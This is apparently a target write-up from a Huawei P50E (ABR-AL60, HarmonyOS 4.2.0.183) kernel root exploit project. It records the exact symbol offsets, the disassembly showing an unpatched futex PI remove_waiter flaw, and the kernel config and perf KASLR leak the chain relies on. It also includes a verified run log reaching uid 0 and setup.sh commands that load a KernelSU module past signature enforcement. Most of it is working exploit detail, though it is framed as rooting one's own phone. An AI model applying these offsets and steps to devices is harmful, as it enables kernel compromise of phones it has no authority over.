# ABR-AL60 (HUAWEI P50E) · HarmonyOS 4.2.0.183

Status: **verified on hardware** (2026-12-12), `attempt 1`, `loader rc=0`.

| | |
|---|---|
| Device | HUAWEI ABR-AL60 (P50E), `HWABR-QL` |
| Firmware | `ABR-AL60 4.2.0.183(C00E180R2P3)` |
| Kernel | `5.4.86-qgki-gc527d92b6c87-dirty` (built 2025-06-20) |
| Android | 12 (SDK 31), EMUI 14.2.0 |
| SoC | SM7325 (SD820/SD778G-class), 4×A55 + 3×A78 |
| boot.img sha256 | `57b4edf9d71c03c1890f9f625135049dea7824a8a36815ef912058e3783f4ded` (kernel Image) |
| target dir | `exploit/src/jad-ABR-AL60_4.2.0.183/` |

## What had to differ from 4.2.0.211

Same 5.4.86-qgki tree, so the target was derived from `jad-JAD-AL00_4.2.0.211`
rather than written from scratch. 16 of the 20 anchors and every struct offset
are byte-identical; only two moved:

| Define | 4.2.0.211 | **4.2.0.183** | delta |
|---|---|---|---|
| `SLIDE_SCHEDULE_IMAGE` | `0xffffffc011b9d678` | `0xffffffc011b9c648` | −0x1030 |
| `SLIDE_PCPU_BASE_ADDR_IMAGE` | `0xffffffc012c90da0` | `0xffffffc012c90920` | −0x480 |

The shift is regional, not global — a code span around
`0x11b8_0000..0x11ba_8000` is 0x1030 smaller in this build and the `.data`
tail 0x480 smaller. `SLIDE_SCHEDULE_WIN_START/END` stay `0x34`/`0x820`:
`mrs x27, sp_el0` is still at `__schedule+0x34` and
`ldp x28, x27, [sp, #0x30]` at `+0x820`.

`ktab.h` starts from the 4.2.0.211 table (159/209 identical here) and replaces
the other 50 from this device's own kallsyms. All 209 entries resolve exactly
and cover the module's 209 undefined symbols with no gaps.

## Vulnerable: confirmed in the binary

`remove_waiter()` at `0xffffffc01039086c` is **unpatched**:

```
mrs  x20, sp_el0            ; current
add  x21, x20, #0x8ac       ; &current->pi_lock
str  xzr, [x20, #2256]      ; current->pi_blocked_on = NULL  (0x8d0)
bl   rt_mutex_adjust_prio_chain
```

No `ldr x?, [waiter, #48]` anywhere in the function, which a patched kernel
would have. Call path is intact:
`futex_requeue+0xe98 → rt_mutex_start_proxy_lock+0x48 → remove_waiter`.

Relevant config:

```
CONFIG_FUTEX_PI=y / CONFIG_HW_FUTEX_PI=y    vulnerable path present
CONFIG_RANDOMIZE_KSTACK_OFFSET              not set  -> stack reuse is deterministic
CONFIG_VMAP_STACK                           not set  -> stack lives in linear map
CONFIG_PANIC_ON_OOPS=y                      a failed walk panics + watchdog reboots
CONFIG_MODULE_SIG_FORCE=y                   sig_enforce must be zeroed first
CONFIG_SECURITY_SELINUX_DEVELOP             not set  -> matches the target's assumption
kernel.perf_event_paranoid = -1             perf KASLR leak works from shell (uid 2000)
```

## Manager APK: version must match the driver

**This is the one thing that will waste your afternoon if you get it wrong.**

The bundled `kernelsu.ko` is `KSU_VERSION 32730`, `uapi_version 6`. The
manager has to agree with it:

| Manager | versionCode | uapi | Result |
|---|---|---|---|
| official v3.2.5 | 32525 | 2 | red banners: manager and uapi both too old, UI unusable |
| official v3.3.1 | 32680 | 5 | uapi warnings clear, still "需要更新管理器" |
| **fork v3.3.1-50** | **32730** | **6** | **clean, zero banners** |
| official v3.3.2 | 32767 | — | *would* flip to "内核版本过低" — do not use |

The official tree never shipped a 32730 build; that version comes from the
`backslashxx` KernelSU fork the `.ko` was built from. Official releases are
signed with a different key, so they cannot overwrite the fork build — expect
`INSTALL_FAILED_UPDATE_INCOMPATIBLE` and a data-losing uninstall.

Because the fork's repository has gone private/404, the APK currently circulates
through mirror posts. Verify the SHA-256 against a second source and scan it
before installing: whatever you install here ends up holding root.

### Install the manager before running setup.sh

`setup.sh` stops the manager (`am force-stop`) while the chain runs, then
"crowns" it afterwards by calling `mkappid <userId>`, which installs the driver
fd into the manager and logs `install fd for manager: <uid>` to dmesg.

If the manager is **not installed** when setup.sh runs, `dumpsys package` yields
no userId, `appid=` comes out empty, and the run ends with `loader rc=1` even
though root itself worked:

```
--- crown manager ---
appid=
=== loader done ... rc=1
FAIL: loader rc=1
```

You still get `su`, but the manager UI will not be bound. Order matters:
**install manager → reboot → wait → run setup.sh**.

`mkappid` reports `rc=-1 errno=22` even when it succeeds; judge by dmesg, not by
its return value.

## Verified run

```
--- attempt 1/3  rd=/data/local/tmp/ksu_run_20261212_191056
chain launched
kernelsu 290816 0 - Live 0x0000000000000000 (OE)
--- su check ---
uid=0(root) gid=0(root) groups=0(root) context=u:r:ksu:s0
--- boot_id ---
now  907136ee-e7f5-4f2f-8f0c-3307fba36088
slot 907136ee-e7f5-4f2f-8f0c-3307fba36088      <- restored, write-back OK
--- crown manager ---
appid=10422
[23165:main]KernelSU: install fd for manager: 10422
act=me.weishu.kernelsu/.ui.MainActivity
=== loader done up=760 fw=2171 rc=0
=== SUCCESS (firmware 4.2.0.183, attempt 1)
```

Final state: `kernelsu 290816 1 - Live (OE)` (refcount 1 = manager bound),
`su -c id` → `u:r:ksu:s0`, SELinux still `Enforcing`.

Notable: this succeeded on the **first** attempt at load average 14.2. The
earlier `gap=0` reading is harmless — the carrier payload lands on the failing
`setsockopt` too, because `do_ip_setsockopt` copies 0x108 bytes into its stack
frame before validating the multicast group.

## `--escalate` is broken upstream (not this target)

`slide_run_escalate()` declares `comm_want = "ghostloc"` but never calls
`prctl(PR_SET_NAME, "ghostloc")`, unlike `slide_run_ksu_bypass()` which sets its
`gk%05d` name first. So the comm check compares the process's real name against
`"ghostloc"` and always fails:

```
[*] escalate: candidate 1/1 task=ffffff80dbd21f80 (n=9)
[*] escalate: candidate ffffff80dbd21f80 rejected (comm=2f72650064006c67)  <- "gl\0d\0er/"
```

The rest of that path is fine: perf's `__schedule` sampling produced consistent
`x27` values inside the `[0x34, 0x820]` window, so the new `SLIDE_SCHEDULE_IMAGE`
anchor is correct. Use `--ksu-bypass` (what `setup.sh` uses) rather than
`--escalate`.

The write, leaf-zero and read primitives were all confirmed individually on this
device before the full chain ran.

## Known deviations in the shipped .ko

`ksu/patches/ksu_keep_seccomp_mgr.py` is **not applied** to the distributed
`kernelsu.ko` (567,328 bytes, md5 `aed86a2c6d96b2284c44a307a2c554c7` — matches
`ksu/README.md`, so the binary is the recipe's product). The manager process
therefore shows `Seccomp: 0` while e.g. `systemui` shows `2`.

Disassembly of `ksu_task_fix_setuid` in the shipped `.ko` shows no
`bl disable_seccomp`, so it is unclear whether the fork calls it inline or the
source never had that branch. Practical impact is low (the manager is your own
root UI), but the patch's stated intent is not met. Do not re-flash anything to
"fix" this — it is not worth rebuilding against a vendor kernel tree.

## Using it day to day

Root is **memory-only**: a cold boot removes the module and `su` is gone. Every
boot needs the chain re-run (~2 min). Zygisk/LSPosed modules will not load —
`/data/adb/modules` is not processed at boot for a late-loaded LKM.

```sh
# on the phone, from Termux or adb shell
cd /data/local/tmp/ghostlock
sh setup.sh          # or ./setup.sh; it detects device vs PC
```

`setup.sh` refuses below `uptime 360s`, force-stops the manager, rotates
`GHOST_CPU` across retries so a poisoned `wait_lock` only costs one core, and
reboots/retries up to 3 times.

Do **not** `cat /proc/sys/kernel/random/boot_id` before running: the write
primitive needs `sysctl_bootid[0..3]` to be zero, and setup.sh is what captures
the clean value into `gl.slot` before any ghost write.
